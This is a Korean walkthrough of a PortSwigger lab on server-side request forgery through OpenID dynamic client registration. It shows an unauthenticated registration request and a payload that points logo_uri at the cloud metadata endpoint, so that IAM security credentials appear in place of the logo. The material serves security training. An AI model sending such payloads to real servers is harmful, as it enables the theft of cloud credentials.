# OpenID 동적 클라이언트 등록을 이용한 SSRF

- 원문: [Lab](https://portswigger.net/web-security/oauth/openid/lab-oauth-ssrf-via-openid-dynamic-client-registration)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

OpenID 동적 클라이언트 등록으로 SSRF.

## 풀이

OpenID 동적 클라이언트 등록(`/reg`)이 인증 없이 열려 있고, 등록 메타데이터의 `logo_uri`를 서버가 가져오면서 SSRF가 된다.

1. `/.well-known/openid-configuration`에서 등록 엔드포인트 `/reg`를 확인한다.
2. 인증 없이 클라이언트를 등록한다:

```
POST /reg HTTP/1.1
Host: oauth-YOUR-OAUTH-SERVER.oauth-server.net
Content-Type: application/json

{"redirect_uris":["https://example.com"]}
```

응답의 `client_id` 확보.
3. Authorize 페이지가 클라이언트 로고를 `/client/CLIENT-ID/logo`에서 가져온다. 등록 시 `logo_uri`에 내부 메타데이터 주소를 지정한다:

```
{"redirect_uris":["https://example.com"],
 "logo_uri":"http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"}
```

4. 로고를 로드시키면 서버가 그 URL을 가져와 내부 응답(크리덴셜)이 로고 자리에 노출된다.

## 포인트

- 인증 없는 동적 등록 + 서버가 가져오는 `logo_uri` → 내부 메타데이터 SSRF.
